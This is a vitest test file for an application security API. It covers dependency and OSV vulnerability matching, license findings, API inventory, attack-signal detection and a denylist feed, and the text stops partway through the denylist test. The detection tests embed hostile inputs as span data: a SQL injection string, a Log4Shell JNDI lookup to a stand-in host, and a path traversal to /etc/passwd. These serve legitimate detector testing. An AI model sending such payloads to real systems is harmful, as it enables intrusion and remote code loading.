// Application Security REST API: SBOM and lockfile ingestion with OSV matching (online with a stubbed
// OSV, offline imports), license policy, the findings workflow, the API inventory and the trace/log
// scanner, attack signals and paging, the edge denylist feed, IaC and secret scans, and permissions.
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { OsvFetch } from '../src/security/appsec/osv';
import { setOsvFetch } from '../src/security/appsec/osv';
import { scanTraces } from '../src/security/appsec/scanner';
import type {
  AppsecFinding,
  AppsecOverview,
  AppsecSettingsResponse,
  ApiInventory,
  AttackSignal,
  DenylistEntry,
  FindingDetail,
  FindingList,
  SbomIngestResult,
  ScanResult,
  SignalDetail,
} from '../src/security/appsec/types';
import { writeLogs } from '../src/telemetry/logs/store';
import { writeSpans } from '../src/telemetry/traces/store';
import { bootApm, span, type Session } from './apm-fixtures';

let s: Session;
let viewer: string;
let responder: { id: string; cookie: string };
let oncall: { id: string };

const MISSING = '00000000-0000-4000-8000-000000000000';

const LODASH_VULN = {
  id: 'GHSA-35jh-r3h4-6jhm',
  aliases: ['CVE-2021-23337'],
  summary: 'Command Injection in lodash',
  details: 'lodash versions prior to 4.17.21 are vulnerable to Command Injection via the template function.',
  modified: '2024-01-01T00:00:00Z',
  published: '2021-02-15T00:00:00Z',
  severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H' }],
  affected: [{ package: { ecosystem: 'npm', name: 'lodash' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed: '4.17.21' }] }] }],
  references: [{ type: 'ADVISORY', url: 'https://nvd.nist.gov/vuln/detail/CVE-2021-23337' }],
};

const DJANGO_VULN = {
  id: 'GHSA-test-dj01-0001',
  aliases: ['CVE-2099-0001'],
  summary: 'SQL injection in a test advisory',
  modified: '2024-02-01T00:00:00Z',
  severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }],
  affected: [{ package: { ecosystem: 'PyPI', name: 'Django' }, ranges: [{ type: 'ECOSYSTEM', events: [{ introduced: '4.2' }, { fixed: '4.2.8' }] }] }],
};

const SPEC = `openapi: 3.0.3
info: { title: Checkout API, version: 2.1.0 }
security: [{ bearer: [] }]
paths:
  /orders/{orderId}:
    get: { operationId: getOrder, summary: Fetch an order }
  /orders:
    post: { operationId: createOrder }
  /cart:
    get: { operationId: getCart, deprecated: true }
`;

const K8S = `apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      containers:
        - name: app
          image: nginx:latest
          securityContext:
            privileged: true
`;

function lockfile(deps: Record<string, { version: string; license?: string; dev?: boolean }>): string {
  const ranges = (dev: boolean) => Object.fromEntries(Object.entries(deps).filter(([, d]) => !!d.dev === dev).map(([n, d]) => [n, `^${d.version}`]));
  const packages: Record<string, unknown> = { '': { name: 'checkout', version: '1.0.0', dependencies: ranges(false), devDependencies: ranges(true) } };
  for (const [name, d] of Object.entries(deps)) packages[`node_modules/${name}`] = { version: d.version, ...(d.license ? { license: d.license } : {}), ...(d.dev ? { dev: true } : {}) };
  return JSON.stringify({ name: 'checkout', lockfileVersion: 3, packages });
}

const CHECKOUT_DEPS = {
  lodash: { version: '4.17.20', license: 'MIT' },
  express: { version: '4.18.2', license: 'MIT' },
  'gpl-widget': { version: '1.0.0', license: 'GPL-3.0-only' },
  vitest: { version: '1.0.0', license: 'MIT', dev: true },
};

/** A request with a raw body (CI uploads) and cookie or API key auth. */
function raw(method: 'POST' | 'PUT', url: string, payload: string, opts: { type?: string; cookie?: string; token?: string } = {}) {
  return s.opsvorn.app.inject({
    method,
    url: `/api/v1${url}`,
    payload,
    headers: { 'content-type': opts.type ?? 'text/plain', ...(opts.token ? { authorization: `Bearer ${opts.token}` } : { cookie: opts.cookie ?? s.cookie }) },
  });
}

function feed(format: string, headers: Record<string, string> = { cookie: '' }) {
  return s.opsvorn.app.inject({ method: 'GET', url: `/appsec/v1/denylist?format=${format}`, headers: headers.cookie === '' ? { ...headers, cookie: s.cookie } : headers });
}

const scan = () => s.ok<Record<string, number>>('POST', '/appsec/scanner/run', { body: { lagMs: 0 } });

async function findings(query: string, cookie?: string): Promise<FindingList> {
  return s.ok<FindingList>('GET', `/appsec/findings?${query}`, cookie ? { cookie } : {});
}

async function findingBy(query: string, pred: (f: AppsecFinding) => boolean): Promise<AppsecFinding> {
  const f = (await findings(query)).findings.find(pred);
  if (!f) throw new Error(`no finding for ${query}`);
  return f;
}

const json = (body: unknown) => ({ ok: true, status: 200, json: async () => body });

beforeAll(async () => {
  s = await bootApm();
  viewer = (await s.addUser('Vera', 'viewer')).cookie;
  responder = await s.addUser('Rita', 'responder');
  const policy = await s.ok<{ id: string }>('POST', '/escalation-policies', { body: { name: 'Security policy', steps: [{ delayMinutes: 5, targets: [{ type: 'user', id: responder.id }] }] } });
  oncall = await s.ok('POST', '/services', { body: { name: 'Security On-call', escalationPolicyId: policy.id } });
}, 60_000);

afterAll(async () => {
  setOsvFetch(null);
  await s?.opsvorn.close();
});

describe('dependencies and OSV', () => {
  it('queries OSV online, downloads the records it returns and reports outages without failing uploads', async () => {
    const calls: string[] = [];
    const stub: OsvFetch = async (url, init) => {
      calls.push(`${init.method} ${url.replace(/^https?:\/\/[^/]+/, '')}`);
      if (url.endsWith('/v1/querybatch')) {
        const { queries } = JSON.parse(init.body!) as { queries: Array<{ package: { name: string } }> };
        return json({ results: queries.map((q) => (q.package.name === 'django' ? { vulns: [{ id: DJANGO_VULN.id, modified: DJANGO_VULN.modified }] } : {})) });
      }
      if (url.endsWith(`/v1/vulns/${DJANGO_VULN.id}`)) return json(DJANGO_VULN);
      return { ok: false, status: 404, json: async () => ({}) };
    };
    setOsvFetch(stub);
    const res = await raw('POST', '/appsec/sboms?service=search&filename=requirements.txt', 'Django==4.2.0\nrequests==2.31.0\n');
    expect(res.statusCode).toBe(201);
    const body = res.json<SbomIngestResult>();
    expect(body).toMatchObject({ packages: 2, added: 2, osv: { queried: 2, vulns: 1, error: null }, findings: { opened: 1, open: 1 } });
    expect(body.sbom).toMatchObject({ service: 'search', manifest: 'requirements.txt', format: 'requirements', source: 'ui', current: true });
    expect(calls).toEqual(['POST /v1/querybatch', `GET /v1/vulns/${DJANGO_VULN.id}`]);
    const f = await findingBy('service=search', (x) => x.ruleId === DJANGO_VULN.id);
    expect(f).toMatchObject({ kind: 'vulnerability', severity: 'critical', score: 9.8, packageName: 'django', packageVersion: '4.2.0', fixedVersion: '4.2.8', status: 'open' });

    // Cached answers are reused; an outage is reported but the upload still succeeds.
    setOsvFetch(async () => ({ ok: false, status: 503, json: async () => ({}) }));
    const outage = await raw('POST', '/appsec/sboms?service=search&filename=requirements.txt', 'Django==4.2.0\nrequests==2.31.0\nflask==2.3.2\n');
    expect(outage.statusCode).toBe(201);
    expect(outage.json<SbomIngestResult>()).toMatchObject({ added: 1, osv: { cached: 2, error: expect.stringContaining('HTTP 503') }, findings: { opened: 0, open: 1 } });
  });

  it('imports OSV dumps offline and matches lockfiles, licenses and envelopes', async () => {
    setOsvFetch(async () => {
      throw new Error('offline mode must not call OSV');
    });
    await s.ok('PUT', '/appsec/settings', { body: { osvMode: 'offline' } });
    expect((await s.call('POST', '/appsec/osv/import', { body: '' })).statusCode).toBe(400);
    const importedAt = Date.now();
    const imported = await s.ok('POST', '/appsec/osv/import', { body: [LODASH_VULN, { summary: 'a record without an id' }] });
    expect(imported).toMatchObject({ imported: 1, skipped: 1, sync: { error: null } });
    const osvStatus = (await s.ok<AppsecSettingsResponse>('GET', '/appsec/settings')).status.osv;
    expect(Date.parse(osvStatus.lastSyncAt ?? '')).toBeGreaterThanOrEqual(importedAt);

    const res = await raw('POST', '/appsec/sboms?service=checkout&filename=package-lock.json', lockfile(CHECKOUT_DEPS), { type: 'application/json' });
    expect(res.statusCode).toBe(201);
    const up = res.json<SbomIngestResult>();
    expect(up).toMatchObject({ packages: 4, osv: { error: null, vulns: 1 }, findings: { opened: 2, open: 2 } });
    expect(up.sbom).toMatchObject({ service: 'checkout', manifest: 'package-lock.json', format: 'package-lock', direct: 4 });

    const vuln = await findingBy('service=checkout&kind=vulnerability', () => true);
    expect(vuln).toMatchObject({
      ruleId: LODASH_VULN.id,
      title: 'lodash@4.17.20: Command Injection in lodash',
      severity: 'high',
      score: 7.2,
      ecosystem: 'npm',
      fixedVersion: '4.17.21',
      details: expect.objectContaining({ aliases: ['CVE-2021-23337'] }),
    });
    const lic = await findingBy('service=checkout&kind=license', () => true);
    expect(lic).toMatchObject({ title: 'gpl-widget: GPL-3.0-only is not allowed by the license policy', severity: 'medium', packageName: 'gpl-widget' });

    // The web upload sends an envelope; stored records match offline.
    const env = await s.ok<SbomIngestResult>('POST', '/appsec/sboms', { body: { service: 'payments', filename: 'requirements.txt', content: 'django==4.2.1\n' } });
    expect(env).toMatchObject({ packages: 1, osv: { queried: 0, error: null }, findings: { opened: 1 } });

    const byAlias = await s.ok<{ vuln: { id: string }; total: number; findings: AppsecFinding[] }>('GET', '/appsec/vulnerabilities/CVE-2021-23337');
    expect(byAlias.vuln.id).toBe(LODASH_VULN.id);
    expect(byAlias.findings.map((f) => f.service)).toEqual(['checkout']);
    expect((await s.call('GET', '/appsec/vulnerabilities/CVE-1999-0000')).statusCode).toBe(404);
    expect((await s.call('GET', '/appsec/vulnerabilities/%3Cscript%3E')).statusCode).toBe(400);

    const libs = await s.ok<{ libraries: Array<{ name: string; version: string; vulns: number; maxSeverity: string | null; fixedVersion: string | null; services: string[] }> }>('GET', '/appsec/libraries?vulnerable=true');
    // One row per version: search runs django 4.2.0, payments 4.2.1.
    expect(libs.libraries.map((l) => `${l.name}@${l.version}`).sort()).toEqual(['django@4.2.0', 'django@4.2.1', 'lodash@4.17.20']);
    expect(libs.libraries.find((l) => l.name === 'lodash')).toMatchObject({ vulns: 1, maxSeverity: 'high', fixedVersion: '4.17.21', services: ['checkout'] });
    const licenses = await s.ok<{ deny: string[]; licenses: Array<{ license: string; denied: boolean }> }>('GET', '/appsec/licenses');
    expect(licenses.deny).toContain('GPL-*');
    expect(licenses.licenses.find((l) => l.license === 'GPL-3.0-only')).toMatchObject({ denied: true });
    expect(licenses.licenses.find((l) => l.license === 'MIT')).toMatchObject({ denied: false });

    const sboms = await s.ok<{ sboms: Array<{ id: string; service: string }> }>('GET', '/appsec/sboms?service=checkout&current=true');
    expect(sboms.sboms).toHaveLength(1);
    const detail = await s.ok<{ packages: Array<{ name: string; direct: boolean; dev: boolean }> }>('GET', `/appsec/sboms/${sboms.sboms[0]!.id}`);
    expect(detail.packages.find((p) => p.name === 'vitest')).toMatchObject({ direct: true, dev: true });
  });

  it('fixes findings that disappear and reopens them when they come back', async () => {
    const without = { ...CHECKOUT_DEPS } as Record<string, { version: string; license?: string; dev?: boolean }>;
    delete without.lodash;
    const gone = await raw('POST', '/appsec/sboms?service=checkout&filename=package-lock.json', lockfile(without));
    expect(gone.json<SbomIngestResult>()).toMatchObject({ removed: 1, findings: { fixed: 1, open: 1 } });
    expect(await findingBy('service=checkout&kind=vulnerability&status=fixed', () => true)).toMatchObject({ statusReason: 'No longer detected', fixedAt: expect.any(String) });

    const back = await raw('POST', '/appsec/sboms?service=checkout&filename=package-lock.json', lockfile(CHECKOUT_DEPS));
    expect(back.json<SbomIngestResult>()).toMatchObject({ added: 1, findings: { reopened: 1, open: 2 } });
    expect(await findingBy('service=checkout&kind=vulnerability', () => true)).toMatchObject({ status: 'open', statusReason: 'Reintroduced', fixedAt: null });
  });

  it('rejects empty, unknown and unnamed manifests', async () => {
    expect((await raw('POST', '/appsec/sboms?service=checkout', '')).statusCode).toBe(400);
    const unknown = await raw('POST', '/appsec/sboms?service=checkout', 'hello world');
    expect(unknown.statusCode).toBe(400);
    expect(unknown.json().error).toMatch(/Unrecognized manifest/);
    const unnamed = await raw('POST', '/appsec/sboms?filename=requirements.txt', 'flask==2.3.2\n');
    expect(unnamed.statusCode).toBe(400);
    expect(unnamed.json().error).toMatch(/service is required/);
  });
});

describe('findings workflow', () => {
  it('validates and applies triage, assignment and bulk updates', async () => {
    const vuln = await findingBy('service=checkout&kind=vulnerability', () => true);
    const lic = await findingBy('service=checkout&kind=license', () => true);
    expect((await s.call('PATCH', `/appsec/findings/${vuln.id}`, { body: {} })).statusCode).toBe(400);
    expect((await s.call('PATCH', `/appsec/findings/${vuln.id}`, { body: { status: 'risk_accepted' } })).statusCode).toBe(400);
    expect((await s.call('PATCH', `/appsec/findings/${vuln.id}`, { body: { status: 'risk_accepted', reason: 'Not exposed', until: '2001-01-01' } })).statusCode).toBe(400);
    expect((await s.call('PATCH', `/appsec/findings/${vuln.id}`, { body: { assigneeId: MISSING } })).statusCode).toBe(400);
    expect((await s.call('PATCH', `/appsec/findings/${MISSING}`, { body: { status: 'in_progress' } })).statusCode).toBe(404);
    expect((await s.call('PATCH', `/appsec/findings/${vuln.id}`, { body: { status: 'in_progress' }, cookie: viewer })).statusCode).toBe(403);

    const updated = await s.ok<FindingDetail>('PATCH', `/appsec/findings/${vuln.id}`, { body: { status: 'in_progress', assigneeId: responder.id }, cookie: responder.cookie });
    expect(updated.finding).toMatchObject({ status: 'in_progress', assignee: { id: responder.id, name: 'Rita' }, statusBy: { id: responder.id } });
    expect((await findings('assignee=me', responder.cookie)).findings.map((f) => f.id)).toEqual([vuln.id]);

    const detail = await s.ok<FindingDetail>('GET', `/appsec/findings/${vuln.id}`, { cookie: viewer });
    expect(detail.vuln).toMatchObject({ id: LODASH_VULN.id, aliases: ['CVE-2021-23337'], cvssScore: 7.2 });
    expect(detail.manifests).toEqual([expect.objectContaining({ manifest: 'package-lock.json', direct: true, dev: false })]);
    expect(detail.remediation).toContain('4.17.21');
    expect(detail.markdown).toContain(`/app-security/findings?id=${vuln.id}`);
    expect(detail.markdown).toContain('CVE-2021-23337');

    const until = new Date(Date.now() + 30 * 86_400_000).toISOString();
    expect(await s.ok('POST', '/appsec/findings/bulk', { body: { ids: [vuln.id, lic.id], status: 'risk_accepted', reason: 'Accepted until the Q3 upgrade', until } })).toEqual({ updated: 2 });
    const accepted = await findings('status=risk_accepted&sort=severity');
    expect(accepted.findings.map((f) => f.id)).toEqual([vuln.id, lic.id]);
    expect(accepted.findings[0]).toMatchObject({ statusReason: 'Accepted until the Q3 upgrade', statusUntil: until });
    expect(accepted.counts.status.risk_accepted).toBe(2);
    expect((await s.call('GET', '/appsec/findings?status=bogus')).statusCode).toBe(400);
  });

  it('opens a case in a case project when the Cases API exists, and asks for the Markdown copy otherwise', async () => {
    const vuln = await findingBy('service=checkout&kind=vulnerability', () => true);
    const open = (body: Record<string, unknown> = {}) => s.call('POST', `/appsec/findings/${vuln.id}/case`, { body });
    const projects = await s.call('GET', '/case-projects');
    if (projects.statusCode === 404) {
      const res = await open();
      expect(res.statusCode).toBe(501);
      expect(res.json().error).toMatch(/Markdown/);
      return;
    }
    // Cases API present (merged builds): checks the payload against the real contract.
    const list = projects.json() as Array<{ key: string; archived?: boolean }>;
    if (!list.some((p) => !p.archived)) expect((await open()).statusCode).toBe(409);
    if (!list.some((p) => p.key === 'SEC')) await s.ok('POST', '/case-projects', { body: { key: 'SEC', name: 'Security' } });
    expect((await open({ projectId: 'NOPE' })).statusCode).toBe(404);
    const res = await open({ projectId: 'sec' });
    expect(res.statusCode).toBe(201);
    const { caseId, caseUrl } = res.json() as { caseId: string; caseUrl: string };
    expect(caseUrl).toBe(`/cases/${caseId}`);
    const priority = { critical: 'P1', high: 'P2', medium: 'P3', low: 'P4' }[vuln.severity];
    expect(await s.ok('GET', `/cases/${caseId}`)).toMatchObject({ projectKey: 'SEC', priority, source: { kind: 'finding', ref: vuln.id } });
    expect(await s.ok('POST', `/appsec/findings/${vuln.id}/case`, { body: {} })).toMatchObject({ created: false, caseId });
  });

  it('re-evaluates license findings when the policy changes', async () => {
    await s.ok('PUT', '/appsec/settings', { body: { licenseDeny: [] } });
    expect(await findingBy('service=checkout&kind=license', () => true)).toMatchObject({ status: 'fixed', statusReason: 'No longer detected' });
    await s.ok('PUT', '/appsec/settings', { body: { licenseDeny: ['GPL-*', 'AGPL-*', 'SSPL-1.0'] } });
    expect(await findingBy('service=checkout&kind=license', () => true)).toMatchObject({ status: 'open', statusReason: 'Reintroduced' });
  });
});

describe('API inventory', () => {
  it('compares traced endpoints with the OpenAPI spec', async () => {
    const put = await raw('PUT', '/appsec/api/specs/checkout', SPEC, { type: 'application/yaml' });
    expect(put.statusCode).toBe(200);
    expect(put.json()).toMatchObject({ service: 'checkout', title: 'Checkout API', version: '2.1.0', format: 'openapi-3', operations: 3 });
    expect((await raw('PUT', '/appsec/api/specs/checkout', '{"hello": "world"}')).statusCode).toBe(400);
    expect((await raw('PUT', '/appsec/api/specs/checkout', '   ')).statusCode).toBe(400);

    const t0 = (Date.now() - 120_000) * 1000;
    const http = (service: string, method: string, route: string, attrs: Record<string, unknown>, i: number) =>
      span({ service, name: `${method} ${route}`, resource: `${method} ${route}`, kind: 'server', startUs: t0 + i * 1000, attributes: { 'http.request.method': method, 'http.route': route, 'http.response.status_code': 200, ...attrs } });
    const res = await writeSpans(s.opsvorn.ctx, [
      http('checkout', 'GET', '/orders/:orderId', { 'url.path': '/orders/42', 'client.address': '10.0.0.5', 'http.request.header.authorization': 'Bearer x' }, 0),
      http('checkout', 'GET', '/cart', { 'client.address': '10.0.0.6', 'http.request.header.cookie': 'sid=1' }, 1),
      http('checkout', 'GET', '/internal/debug', { 'url.path': '/internal/debug', 'url.query': 'email=a%40example.com', 'client.address': '198.51.100.7', 'http.request.header.user-agent': 'curl/8' }, 2),
      // A sampled span stands for `weight` requests.
      { ...http('payments', 'POST', '/charges', { 'client.address': '10.0.0.7' }, 3), weight: 10 },
      http('checkout', 'OPTIONS', '/orders', { 'client.address': '10.0.0.8' }, 4),
    ]);
    expect(res.rejected).toBe(0);
    expect(await scan()).toMatchObject({ spans: 5, requests: 14, endpoints: 4, detections: 0 });

    const inv = await s.ok<ApiInventory>('GET', '/appsec/api/endpoints?service=checkout', { cookie: viewer });
    const by = Object.fromEntries(inv.endpoints.map((e) => [`${e.method} ${e.route}`, e]));
    expect(Object.keys(by).sort()).toEqual(['GET /cart', 'GET /internal/debug', 'GET /orders/:orderId', 'POST /orders']);
    expect(by['GET /orders/:orderId']).toMatchObject({ status: 'documented', operationId: 'getOrder', authSeen: 1, tags: [] });
    expect(by['GET /cart']).toMatchObject({ status: 'zombie', tags: ['deprecated'] });
    expect(by['GET /internal/debug']).toMatchObject({ status: 'shadow', piiKeys: ['email'], samplePath: '/internal/debug' });
    expect(by['GET /internal/debug']!.tags).toEqual(['unauthenticated', 'pii', 'public']);
    expect(by['POST /orders']).toMatchObject({ status: 'orphan', lastSeen: null, operationId: 'createOrder' });
    expect(inv.counts).toMatchObject({ total: 4, documented: 1, zombie: 1, shadow: 1, orphan: 1, unauthenticated: 1, pii: 1, public: 1 });

    const shadow = await s.ok<ApiInventory>('GET', '/appsec/api/endpoints?status=shadow,no_spec');
    expect(shadow.endpoints.map((e) => `${e.service} ${e.status} ${e.method} ${e.route}`).sort()).toEqual(['checkout shadow GET /internal/debug', 'payments no_spec POST /charges']);
    // Service summaries count observed endpoints; spec-only operations are not traffic.
    expect(shadow.services).toEqual([{ service: 'checkout', endpoints: 3, spec: true }, { service: 'payments', endpoints: 1, spec: false }]);

    const specs = await s.ok<{ specs: Array<{ service: string }> }>('GET', '/appsec/api/specs');
    expect(specs.specs.map((x) => x.service)).toEqual(['checkout']);
    const spec = await s.ok<{ raw: string; operations: unknown[] }>('GET', '/appsec/api/specs/checkout');
    expect(spec.raw).toBe(SPEC);
    expect(spec.operations).toHaveLength(3);
  });
});

describe('attack detection', () => {
  it('turns payload attacks into signals that page on-call', async () => {
    expect((await s.call('PUT', '/appsec/settings', { body: { pagingServiceId: MISSING } })).statusCode).toBe(400);
    await s.ok('PUT', '/appsec/settings', { body: { pagingServiceId: oncall.id } });
    const t0 = (Date.now() - 30_000) * 1000;
    await writeSpans(s.opsvorn.ctx, [
      span({
        service: 'checkout',
        name: 'GET /search',
        resource: 'GET /search',
        kind: 'server',
        startUs: t0,
        attributes: { 'http.request.method': 'GET', 'http.route': '/search', 'url.path': '/search', 'url.query': `q=${encodeURIComponent("1' OR '1'='1")}`, 'client.address': '203.0.113.10', 'http.response.status_code': 200, 'user_agent.original': 'Mozilla/5.0' },
      }),
      span({
        service: 'checkout',
        name: 'GET /orders/:orderId',
        resource: 'GET /orders/:orderId',
        kind: 'server',
        startUs: t0 + 1000,
        attributes: { 'http.request.method': 'GET', 'http.route': '/orders/:orderId', 'client.address': '203.0.113.11', 'http.response.status_code': 404, 'http.request.header.x-api-version': '${jndi:ldap://evil.example/a}' },
      }),
    ]);
    expect(await scan()).toMatchObject({ spans: 2, detections: 2, signalsOpened: 2, paged: 2, blocked: 0 });
    expect(await scan()).toMatchObject({ spans: 0, detections: 0 });

    const list = await s.ok<{ signals: AttackSignal[]; total: number; counts: { rule: Record<string, number> } }>('GET', '/appsec/signals', { cookie: viewer });
    expect(list.total).toBe(2);
    expect(list.counts.rule).toEqual({ sqli: 1, jndi: 1 });
    const sqli = list.signals.find((x) => x.rule === 'sqli')!;
    const jndi = list.signals.find((x) => x.rule === 'jndi')!;
    expect(sqli).toMatchObject({ ip: '203.0.113.10', severity: 'high', status: 'open', title: 'SQL injection from 203.0.113.10 against checkout', service: 'checkout', events: 1, blocked: false });
    expect(jndi).toMatchObject({ severity: 'critical', title: 'Log4Shell / JNDI injection from 203.0.113.11 against checkout' });

    const alert = await s.ok('GET', `/alerts/${sqli.alertId}`);
    expect(alert).toMatchObject({ summary: '[AppSec] SQL injection from 203.0.113.10 against checkout', source: 'appsec', severity: 'high', status: 'triggered' });
    expect(alert.details).toContain(`http://opsvorn.test/app-security/attacks/${sqli.id}`);
    expect(await s.ok('GET', `/alerts/${jndi.alertId}`)).toMatchObject({ severity: 'critical' });

    const detail = await s.ok<SignalDetail>('GET', `/appsec/signals/${sqli.id}`);
    expect(detail.events).toEqual([expect.objectContaining({ rule: 'sqli', location: 'query:q', method: 'GET', route: '/search', ip: '203.0.113.10', signalId: sqli.id })]);
    expect(detail.ip).toMatchObject({ ip: '203.0.113.10', private: false, signals: 1, events: 1, blocked: null });
    expect(detail.timeline.reduce((n, b) => n + b.count, 0)).toBe(1);

    const events = await s.ok<{ events: Array<{ rule: string }> }>('GET', '/appsec/attacks');
    expect(events.events.map((e) => e.rule).sort()).toEqual(['jndi', 'sqli']);
    expect(await s.ok('GET', '/appsec/attacks/stats')).toMatchObject({ total: 2 });
    expect((await s.call('GET', '/appsec/ips/not-an-ip')).statusCode).toBe(400);
    const attacked = await s.ok<ApiInventory>('GET', '/appsec/api/endpoints?service=checkout&tag=under_attack');
    expect(attacked.endpoints.map((e) => `${e.method} ${e.route}`).sort()).toEqual(['GET /orders/:orderId', 'GET /search']);

    expect((await s.call('PATCH', `/appsec/signals/${sqli.id}`, { body: {} })).statusCode).toBe(400);
    const resolved = await s.ok<AttackSignal>('PATCH', `/appsec/signals/${sqli.id}`, { body: { status: 'resolved', note: 'Parameterized the search query' }, cookie: responder.cookie });
    expect(resolved).toMatchObject({ status: 'resolved', statusNote: 'Parameterized the search query', statusBy: { id: responder.id } });
    expect(await s.ok('GET', `/alerts/${sqli.alertId}`)).toMatchObject({ status: 'resolved' });
  });

  it('detects brute force in access logs', async () => {
    expect((await s.call('PUT', '/appsec/settings', { body: { detection: { bruteForceThreshold: 2 } } })).statusCode).toBe(400);
    expect((await s.call('PUT', '/appsec/settings', { body: { detection: { allowlist: ['not-an-ip'] } } })).statusCode).toBe(400);
    await s.ok('PUT', '/appsec/settings', { body: { detection: { bruteForceThreshold: 3 } } });
    const now = Date.now();
    const line = (i: number) => `203.0.113.50 - - [01/Jan/2026:00:00:0${i} +0000] "POST /login HTTP/1.1" 401 12 "-" "Mozilla/5.0"`;
    await writeLogs(
      s.opsvorn.ctx,
      [0, 1, 2, 3].map((i) => ({ timestamp: now - 5000 + i * 100, status: 'info' as const, message: line(i), service: 'checkout', source: 'nginx', attributes: {}, tags: {} })),
    );
    const out = await scan();
    expect(out).toMatchObject({ logs: 4, requests: 4, signalsOpened: 1, paged: 1 });
    const list = await s.ok<{ signals: AttackSignal[] }>('GET', '/appsec/signals?rule=brute_force');
    expect(list.signals).toEqual([expect.objectContaining({ ip: '203.0.113.50', severity: 'high', title: 'Brute force from 203.0.113.50 against checkout', alertId: expect.any(Number) })]);
    const detail = await s.ok<SignalDetail>('GET', `/appsec/signals/${list.signals[0]!.id}`);
    expect(detail.events[0]).toMatchObject({ rule: 'brute_force', method: 'POST', path: '/login', httpStatus: 401, logId: expect.any(Number), traceId: null });
  });

  it('scans given traces on demand, behind the watermark, without duplicating events', async () => {
    const old = span({
      service: 'search',
      name: 'GET /files',
      resource: 'GET /files',
      kind: 'server',
      startUs: (Date.now() - 3 * 3_600_000) * 1000,
      attributes: { 'http.request.method': 'GET', 'http.route': '/files', 'url.path': '/files', 'url.query': 'name=../../../etc/passwd', 'client.address': '198.51.100.90', 'http.response.status_code': 200 },
    });
    await writeSpans(s.opsvorn.ctx, [old]);
    expect(await scan()).toMatchObject({ spans: 0, detections: 0 });
    expect(await scanTraces(s.opsvorn.ctx, [old.traceId, 'not a trace id'])).toMatchObject({ spans: 1, detections: 1, signalsOpened: 1 });
    expect(await scanTraces(s.opsvorn.ctx, [old.traceId])).toMatchObject({ spans: 1, detections: 0, signalsOpened: 0 });
    const list = await s.ok<{ signals: AttackSignal[] }>('GET', '/appsec/signals?rule=lfi');
    expect(list.signals).toEqual([expect.objectContaining({ ip: '198.51.100.90', service: 'search', events: 1 })]);
    await s.ok('PATCH', `/appsec/signals/${list.signals[0]!.id}`, { body: { status: 'resolved' } });
  });
});

describe('denylist', () => {
  it('blocks signal sources and serves the edge feed in every format', async () => {
    const { signals } = await s.ok<{ signals: AttackSignal[] }>('GET', '/appsec/signals?rule=sqli');
    const sqli = signals[0]!;
    const first = await s.call('POST', `/appsec/signals/${sqli.id}/block`, { body: { minutes: 60 }, cookie: responder.cookie });
    expect(first.statusCode).toBe(201);
    expect(first.json().entry).toMatchObject({ value: '203.0.113.10', signalId: sqli.id, source: 'manual', reason: 'SQL injection: SQL injection from 203.0.113.10 against checkout', expiresAt: expect.any(String) });
    const again = await s.call('POST', `/appsec/signals/${sqli.id}/block`, { body: {} });
    expect(again.statusCode).toBe(200);
    expect(again.json().created).toBe(false);
    expect((await s.ok<{ signals: AttackSignal[] }>('GET', '/appsec/signals?rule=sqli')).signals[0]!.blocked).toBe(true);
    expect((await s.ok<{ blocked: unknown }>('GET', '/appsec/ips/203.0.113.10')).blocked).toMatchObject({ value: '203.0.113.10' });

    // Disabled: entries are kept but the feed is empty.
    expect(await s.ok('GET', '/appsec/denylist')).toMatchObject({ enabled: false, entries: [expect.objectContaining({ value: '203.0.113.10' })] });
    expect((await feed('json')).json()).toMatchObject({ enabled: false, entries: [] });
    expect((await feed('nginx')).body).toMatch(/^# Opsvorn denylist [0-9a-f]{16}: 0 entries \(enforcement disabled in Opsvorn\)\n$/);

    await s.ok('PUT', '/appsec/settings', { body: { denylist: { enabled: true } } });
    const added = await s.call('POST', '/appsec/denylist', { body: { values: ['198.51.100.0/24', '2001:DB8::1'], reason: 'Botnet' } });
    expect(added.statusCode).toBe(201);
    expect(added.json()).toMatchObject({ created: 2, updated: 0 });
    const wide = await s.call('POST', '/appsec/denylist', { body: { value: '10.0.0.0/7' } });
    expect(wide.statusCode).toBe(400);
    expect(wide.json().error).toMatch(/refusing to block more than a \/8/);
    expect((await s.call('POST', '/appsec/denylist', { body: { value: 'nope' } })).statusCode).toBe(400);
    expect((await s.call('POST', '/appsec/denylist', { body: { value: '192.0.2.1', expiresAt: '2001-01-01T00:00:00Z' } })).statusCode).toBe(400);
    expect((await s.call('POST', '/appsec/denylist', { body: { value: '192.0.2.1' }, cookie: viewer })).statusCode).toBe(403);

    const entries = (await s.ok<{ entries: DenylistEntry[] }>('GET', '/appsec/denylist')).entries;
    const botnet = entries.find((e) => e.value === '198.51.100.0/24')!;
    expect(entries.map((e) => e.value).sort()).toEqual(['198.51.100.0/24', '2001:db8::1', '203.0.113.10']);
    expect(await s.ok('PATCH', `/appsec/denylist/${botnet.id}`, { body: { reason: 'Botnet C2' } })).toMatchObject({ reason: 'Botnet C2', expiresAt: null });

    const nginx = await feed('nginx');
    expect(nginx.headers['cache-control']).toBe('no-cache');
    expect(nginx.body.split('\n').slice(1)).toEqual(['deny 198.51.100.0/24;', 'deny 2001:db8::1;', 'deny 203.0.113.10;', '']);
    expect(nginx.body).toMatch(/^# Opsvorn denylist [0-9a-f]{16}: 3 entries\n/);
    const etag = nginx.headers.etag as string;
    expect(etag).toMatch(/^"nginx-[0-9a-f]{16}"$/);
    expect((await feed('nginx', { cookie: '', 'if-none-match': etag })).statusCode).toBe(304);
    expect((await feed('nginx', { cookie: '', 'if-none-match': `W/${etag}` })).statusCode).toBe(304);
    expect((await feed('text')).body).toBe('198.51.100.0/24\n2001:db8::1\n203.0.113.10\n');
    expect((await feed('haproxy')).body.split('\n').slice(1, 4)).toEqual(['198.51.100.0/24', '2001:db8::1', '203.0.113.10']);
    expect((await feed('envoy')).json().rules).toEqual({
      action: 'DENY',
      policies: {
        'opsvorn-denylist': {
          permissions: [{ any: true }],
          principals: [
            { remote_ip: { address_prefix: '198.51.100.0', prefix_len: 24 } },
            { remote_ip: { address_prefix: '2001:db8::1', prefix_len: 128 } },
            { remote_ip: { address_prefix: '203.0.113.10', prefix_len: 32 } },
          ],
        },
      },
    });
    const doc = (await feed('json')).json();
